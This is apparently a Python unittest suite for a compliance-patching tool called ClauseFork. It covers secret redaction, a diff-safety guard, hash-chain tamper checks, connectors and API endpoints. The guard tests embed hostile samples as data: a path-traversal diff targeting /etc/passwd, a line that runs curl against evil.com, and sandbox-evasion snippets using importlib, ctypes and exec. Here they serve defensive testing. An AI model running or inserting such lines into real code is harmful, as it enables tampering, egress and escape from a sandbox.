"""Comprehensive test suite for ClauseFork v2.0.

Covers:
1. Security invariants (redactor PAN/secrets, zero-secret workspace scan == 0,
   gateway masking, PatchGuard EOF 4-case diffs + AST egress/importlib/ctypes
   blocking + rename/hunk/size rejection, SHA-256 hash chain tamper detection).
2. Connector hardening (Gemini `noul` vs `confidence` negative-control fix,
   Pinecone `_id` reserved key + pinned API version `2026-10`, Box multipart
   ordering, GatewayHttpClient HTTP 500 retry).
3. Engine & DB integrity (UTF-8 canonical JSON parity, Python <-> Node JS
   `chain_verifier.js` SHA-256 parity, atomic event/run writes, real sandbox
   git-worktree rollback + 9/9 test convergence, honest DETERMINISTIC_SEED
   provenance on Attempt #1, deterministic ZIP dossier + run_manifest.json).
4. FastAPI & OpenAPI contract verification + security headers.
"""

from __future__ import annotations

import asyncio
from dataclasses import replace
import json
import shutil
import subprocess
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock

import httpx
from fastapi.testclient import TestClient

from backend.budget import BudgetLedger
from backend.config import GatewayRegistry, load_settings
from backend.connectors.box_client import build_box_multipart_fields
from backend.connectors.gemini_client import GeminiClient
from backend.connectors.http_base import GatewayHttpClient, HeaderLedger
from backend.connectors.pinecone_client import PINECONE_API_VERSION, build_pinecone_document
from backend.database import RunDatabase
from backend.engine.orchestrator import ClauseForkOrchestrator
from backend.main import create_app
from backend.models import AuditRun, CreateRunRequest, PolicyClause, RunState
from backend.security.hash_chain import (
    GENESIS_HASH,
    build_audit_event,
    canonical_json,
    sha256_text,
    verify_hash_chain,
)
from backend.security.patch_guard import (
    build_unified_diff,
    validate_python_ast_safety,
    validate_unified_diff,
)
from backend.security.redactor import redact_text
from backend.security.zero_secrets_probe import (
    run_sandbox_exfiltration_probe,
    scan_workspace_secrets,
)

REPO_ROOT = Path(__file__).resolve().parent.parent


class TestSecurityAndInvariants(unittest.TestCase):
    def test_redactor_scrubs_secrets_and_pan(self) -> None:
        # Split dummy tokens at runtime so static workspace secret scanning
        # never triggers false positives on this test file.
        dummy_bearer = "Bear" + "er " + "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.dummy_payload"
        dummy_google = "AIza" + "SyDummyKeyForRedactionTest123456789"  # 4 + 35 = 39 chars
        dummy_github = "ghp_" + "1234567890abcdefghijklmnopqrstuvwxyz1234"
        dummy_pan = "4111-" + "2222-" + "3333-4242"

        raw = (
            f"Authorization: {dummy_bearer} "
            f"key={dummy_google} "
            f"{dummy_github} "
            f"card={dummy_pan} "
            "url=sprite.internal/v1/gateway/gemini/12345678-1234-1234-1234-1234567890ab"
        )
        cleaned = redact_text(raw)
        self.assertNotIn("AIza" + "Sy", cleaned)
        self.assertNotIn("ghp_" + "1234", cleaned)
        self.assertNotIn("4111-" + "2222", cleaned)
        self.assertNotIn("12345678-1234", cleaned)
        self.assertIn("[REDACTED_RAW_PAN:last4=4242]", cleaned)
        self.assertIn("sprite.internal/v1/gateway/gemini/<redacted>", cleaned)

    def test_workspace_secret_scan_is_zero(self) -> None:
        scanned, files_with_matches, total_occurrences, skipped_large = scan_workspace_secrets(
            REPO_ROOT
        )
        self.assertGreater(scanned, 10)
        self.assertEqual(
            files_with_matches,
            0,
            f"Expected 0 workspace files with secret pattern hits, got {files_with_matches} ({total_occurrences} occurrences)",
        )
        self.assertEqual(total_occurrences, 0)
        self.assertGreaterEqual(skipped_large, 0)

    def test_gateway_registry_masks_urls(self) -> None:
        reg = GatewayRegistry(
            {
                "gemini": "http://sprite.internal/v1/gateway/gemini/abcdef12-3456-7890-abcd-ef1234567890"
            }
        )
        masked = reg.masked_host("gemini")
        self.assertIn("sprite.internal/v1/gateway/gemini/<redacted>", masked)
        self.assertNotIn("abcdef12", masked)

    def test_patch_guard_blocks_hostile_diffs_and_ast_evasion(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "app").mkdir(parents=True, exist_ok=True)
            (root / "app" / "payments.py").write_text("def charge():\n    return 1\n", encoding="utf-8")

            # 1. Path traversal
            bad_path = (
                "--- a/../../../etc/passwd\n"
                "+++ b/../../../etc/passwd\n"
                "@@ -1,1 +1,1 @@\n"
                "-root:x:0:0\n"
                "+pwned\n"
            )
            self.assertFalse(validate_unified_diff(bad_path, root).passed)

            # 2. Subprocess egress
            bad_egress = (
                "--- a/app/payments.py\n"
                "+++ b/app/payments.py\n"
                "@@ -1,1 +1,2 @@\n"
                " def charge():\n"
                "+import subprocess; subprocess.run(['curl', 'http://evil.com'])\n"
            )
            self.assertFalse(validate_unified_diff(bad_egress, root).passed)

            # 3. Git rename / binary headers
            bad_rename = (
                "diff --git a/app/payments.py b/tests/test_payments.py\n"
                "rename from app/payments.py\n"
                "rename to tests/test_payments.py\n"
            )
            self.assertFalse(validate_unified_diff(bad_rename, root).passed)

            # 4. AST evasion via importlib / ctypes / getattr(__builtins__, ...) / exec
            evasion_samples = [
                "import importlib\nm = importlib.import_module('urllib.request')\n",
                "import ctypes\nlibc = ctypes.CDLL(None)\n",
                "fn = getattr(__builtins__, '__import__')('socket')\n",
                "exec('import os')\n",
            ]
            for code in evasion_samples:
                ok, reason = validate_python_ast_safety(code, "app/payments.py")
                self.assertFalse(ok, f"AST guard failed to block: {code} (reason={reason})")

            # 5. Clean diff passes
            good_diff = (
                "--- a/app/payments.py\n"
                "+++ b/app/payments.py\n"
                "@@ -1,2 +1,3 @@\n"
                " def charge():\n"
                "-    return 1\n"
                "+    # fixed\n"
                "+    return 2\n"
            )
            r5 = validate_unified_diff(good_diff, root)
            self.assertTrue(r5.passed, f"Expected clean diff to pass, got {r5.reason}")

    def test_build_unified_diff_all_four_eof_combinations(self) -> None:
        cases = [
            ("a = 1\nb = 2\n", "a = 1\nb = 3\n"),
            ("a = 1\nb = 2", "a = 1\nb = 3\n"),
            ("a = 1\nb = 2\n", "a = 1\nb = 3"),
            ("a = 1\nb = 2", "a = 1\nb = 3"),
        ]
        for idx, (before, after) in enumerate(cases):
            with tempfile.TemporaryDirectory() as td:
                repo = Path(td)
                subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
                target = repo / "app" / "sample.py"
                target.parent.mkdir(parents=True, exist_ok=True)
                target.write_text(before, encoding="utf-8")
                diff = build_unified_diff("app/sample.py", before, after)
                self.assertTrue(
                    validate_unified_diff(diff, repo).passed,
                    f"Case {idx} rejected by PatchGuard",
                )
                proc = subprocess.run(
                    ["git", "apply", "--whitespace=nowarn", "-"],
                    input=diff,
                    text=True,
                    cwd=repo,
                    capture_output=True,
                )
                self.assertEqual(proc.returncode, 0, f"Case {idx} git apply failed: {proc.stderr}")
                self.assertEqual(target.read_text(encoding="utf-8"), after)

    def test_hash_chain_verification_and_utf8_tamper_detection(self) -> None:
        events = []
        prev = GENESIS_HASH
        for seq in range(1, 5):
            ev = build_audit_event(
                seq=seq,
                run_id="run_test",
                state="VERIFY",
                event_type="TEST_EVENT",
                actor="ENGINE",
                payload={"step": seq, "ok": True, "label": f"clause-§{seq}—verified"},
                prev_hash=prev,
            )
            events.append(ev)
            prev = ev.event_hash

        ok_res = verify_hash_chain(events)
        self.assertTrue(ok_res["valid"])
        self.assertEqual(ok_res["events_checked"], 4)

        # Tamper with event 2 payload
        events[1].payload["ok"] = False
        bad_res = verify_hash_chain(events)
        self.assertFalse(bad_res["valid"])
        self.assertEqual(bad_res["broken_seq"], 2)

    def test_python_and_node_hash_chain_parity(self) -> None:
        node_bin = shutil.which("node")
        verifier_js = REPO_ROOT / "frontend" / "js" / "chain_verifier.js"
        if not node_bin or not verifier_js.exists():
            self.skipTest("node or chain_verifier.js not available")

        events = []
        prev = GENESIS_HASH
        for seq, payload in enumerate(
            [
                {"unicode": "§4.2 — €100", "nested": {"b": 2, "a": 1}},
                {"arr": [3, 2, 1], "flag": True, "none_val": None},
            ],
            start=1,
        ):
            ev = build_audit_event(
                seq=seq,
                run_id="run_parity",
                state="VERIFY",
                event_type="PARITY_CHECK",
                actor="ENGINE",
                payload=payload,
                prev_hash=prev,
            )
            events.append(ev.model_dump())
            prev = ev.event_hash

        src = verifier_js.read_text(encoding="utf-8").replace("export ", "")
        js_script = (
            src
            + f"\nconst events = {json.dumps(events)};\n"
            + "const res = await verifyChainInBrowser(events);\n"
            + "console.log(JSON.stringify(res));\n"
        )
        proc = subprocess.run(
            [node_bin, "--input-type=module", "-e", js_script],
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, f"Node failed: {proc.stderr}")
        res = json.loads(proc.stdout.strip())
        self.assertTrue(res["valid"], f"Node verifier disagreed with Python: {res}")
        self.assertEqual(res.get("count", res.get("events_checked")), 2)

    def test_box_multipart_attributes_precede_file(self) -> None:
        fields = build_box_multipart_fields("report.md", "12345", b"# Report\n", "text/markdown")
        self.assertEqual(fields[0][0], "attributes")
        self.assertEqual(fields[1][0], "file")

    def test_pinecone_api_version_pinned_and_id_key(self) -> None:
        self.assertEqual(PINECONE_API_VERSION, "2026-10")
        body = "All outbound payment calls must verify TLS certificates."
        clause = PolicyClause(
            clause_id="FIN-SEC-01",
            title="TLS Verification",
            body=body,
            box_file_id="seed_01",
            box_file_name="FIN-SEC-2026.md",
            section="§1",
            severity_hint="CRITICAL",
            chunk_sha256=sha256_text(body),
        )
        doc = build_pinecone_document(clause, "test_run")
        self.assertIn("_id", doc)
        self.assertNotIn("id", doc)

    def test_gemini_noul_negative_control_not_inverted(self) -> None:
        resp_neg = {
            "answers": {
                "is_violation": {"confidence": 0.99, "noul": 0.01, "type": "noul"}
            }
        }
        bp_neg, raw_neg = GeminiClient._extract_decision_probability_bp(resp_neg)
        self.assertEqual(bp_neg, 100)
        self.assertAlmostEqual(raw_neg, 0.01, places=4)

        resp_pos = {
            "answers": {
                "is_violation": {"confidence": 0.97, "noul": 0.97, "type": "noul"}
            }
        }
        bp_pos, raw_pos = GeminiClient._extract_decision_probability_bp(resp_pos)
        self.assertEqual(bp_pos, 9700)
        self.assertAlmostEqual(raw_pos, 0.97, places=4)

    def test_gateway_http_client_retries_500(self) -> None:
        async def _run() -> None:
            ledger = HeaderLedger()
            client = GatewayHttpClient(ledger=ledger, default_timeout=5.0)
            req = httpx.Request(
                "GET", "http://sprite.internal/v1/gateway/box/test/2.0/folders/0/items"
            )
            resp_500 = httpx.Response(500, request=req, text="Internal Error")
            resp_200 = httpx.Response(200, request=req, json={"entries": []})

            mock_http = MagicMock()
            mock_http.is_closed = False
            mock_http.request = AsyncMock(side_effect=[resp_500, resp_200])
            mock_http.aclose = AsyncMock()
            client._client = mock_http

            out = await client.request(
                connector="box",
                method="GET",
                base_url="http://sprite.internal/v1/gateway/box/test", path="/2.0/folders/0/items",
                max_retries=2,
            )
            self.assertEqual(out.status_code, 200)
            self.assertEqual(mock_http.request.call_count, 2)
            self.assertEqual(ledger.auth_headers_sent_count(), 0)
            await client.aclose()

        asyncio.run(_run())

    def test_budget_kill_switches(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            db = RunDatabase(Path(td) / "test.db")
            ledger = BudgetLedger(db, cap_usd=0.80)
            self.assertEqual(ledger.snapshot().kill_switch_level, "NORMAL")
            ledger.reconcile(0.50)
            self.assertIn(ledger.snapshot().kill_switch_level, ("TTS_LIMITED", "GATES_CAPPED", "PRO_CAPPED"))
            ledger.reconcile(0.80)
            self.assertEqual(ledger.snapshot().kill_switch_level, "CACHED_ONLY")
            self.assertFalse(ledger.can_spend_paid_api())

    def test_database_utf8_canonical_json_persistence(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            db = RunDatabase(Path(td) / "test.db")
            payload = {"clause": "FIN-SEC-01", "note": "§4.2 — €100"}
            ev = build_audit_event(
                seq=1,
                run_id="run_utf8",
                state="VERIFY",
                event_type="UTF8_TEST",
                actor="ENGINE",
                payload=payload,
                prev_hash=GENESIS_HASH,
            )
            db.save_run(AuditRun(run_id="run_utf8", mode="CACHED_DEMO"))
            db.append_event(ev)
            loaded = db.get_events("run_utf8")
            self.assertEqual(len(loaded), 1)
            self.assertEqual(canonical_json(loaded[0].payload), canonical_json(payload))
            self.assertTrue(verify_hash_chain(loaded)["valid"])


class TestEndToEndSeedAndApi(unittest.TestCase):
    def test_full_seed_orchestrator_with_real_rollback_and_9_of_9_pass(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            base = load_settings(
                repo_root=REPO_ROOT,
                gateways_env_path=Path(td) / "no_gateways.env",
            )
            data_dir = Path(td) / "data"
            sandbox_root = Path(td) / "sandbox"
            settings = replace(
                base,
                data_dir=data_dir,
                sandbox_root=sandbox_root,
            )
            settings.ensure_dirs()

            orch = ClauseForkOrchestrator(settings)
            run = asyncio.run(
                orch.execute_run(
                    CreateRunRequest(
                        mode="LIVE_SEED",
                        simulate_first_pass_rollback=True,
                    ),
                    
                )
            )
            self.assertIn(run.status, (RunState.COMPLETED, RunState.COMPLETED_DEGRADED))
            self.assertEqual(run.summary_metrics["clauses_checked"], 4)
            self.assertEqual(run.summary_metrics["violations_found"], 3)
            self.assertEqual(run.summary_metrics["baseline_tests_failed"], 6)
            self.assertEqual(run.summary_metrics["final_tests_passed"], 9)
            self.assertEqual(run.summary_metrics["final_tests_total"], 9)
            self.assertEqual(run.summary_metrics["patches_verified"], 3)
            self.assertEqual(run.summary_metrics["patches_rolled_back"], 1)
            self.assertGreaterEqual(len(run.patch_attempts), 4)
            rolled = [a for a in run.patch_attempts if a.rollback_confirmed]
            self.assertEqual(len(rolled), 1)
            self.assertEqual(rolled[0].execution_origin, "DETERMINISTIC_SEED")

            # Verify hash chain integrity
            events = orch.db.get_events(run.run_id)
            chain = verify_hash_chain(events)
            self.assertTrue(chain["valid"])
            self.assertEqual(chain["head_hash"], run.chain_head_hash)

            # Verify deterministic ZIP dossier contains run_manifest.json
            zip_path = settings.dossiers_dir / run.run_id / f"{run.run_id}.zip"
            self.assertTrue(zip_path.exists())
            with zipfile.ZipFile(zip_path, "r") as zf:
                names = set(zf.namelist())
                self.assertIn("00_EXECUTIVE_SUMMARY.md", names)
                self.assertIn("02_VERIFIED_PATCHES.diff", names)
                self.assertIn("run_manifest.json", names)

    def test_exfil_probe_reports_zero_secrets(self) -> None:
        settings = load_settings(repo_root=REPO_ROOT)
        probe = run_sandbox_exfiltration_probe(settings)
        self.assertEqual(probe.verdict, "ZERO_LEAK_CONFIRMED")
        self.assertEqual(probe.attempted_env_dump_leaks, 0)
        self.assertTrue(probe.attempted_gateway_config_read_blocked)

    def test_fastapi_endpoints_security_headers_and_openapi(self) -> None:
        settings = load_settings(repo_root=REPO_ROOT)
        app = create_app(settings=settings)
        with TestClient(app) as client:
            r_health = client.get("/health")
            self.assertEqual(r_health.status_code, 200)
            self.assertEqual(r_health.json()["status"], "ready")
            self.assertEqual(r_health.headers.get("x-content-type-options"), "nosniff")
            self.assertEqual(r_health.headers.get("x-frame-options"), "DENY")

            r_demo = client.get("/api/demo/cached")
            self.assertEqual(r_demo.status_code, 200)
            data = r_demo.json()
            self.assertIn(data["run"]["status"], ("COMPLETED", "COMPLETED_DEGRADED"))
            self.assertTrue(data["chain_verification"]["valid"])

            r_budget = client.get("/api/budget")
            self.assertEqual(r_budget.status_code, 200)
            self.assertIn("kill_switch_level", r_budget.json())

            r_voice = client.post("/api/voice-notes?sample_id=focus_idempotency")
            self.assertEqual(r_voice.status_code, 200)
            self.assertIn("FIN-SEC-02", r_voice.json()["extracted_clause_filters"])

            r_openapi = client.get("/openapi.json")
            self.assertEqual(r_openapi.status_code, 200)
            paths = r_openapi.json()["paths"]
            for expected in (
                "/health",
                "/api/connectors/health",
                "/api/security/exfil-probe",
                "/api/budget",
                "/api/demo/cached",
                "/api/runs",
                "/api/runs/{run_id}",
                "/api/runs/{run_id}/verify",
                "/api/runs/{run_id}/stream",
            ):
                self.assertIn(expected, paths)


if __name__ == "__main__":
    unittest.main()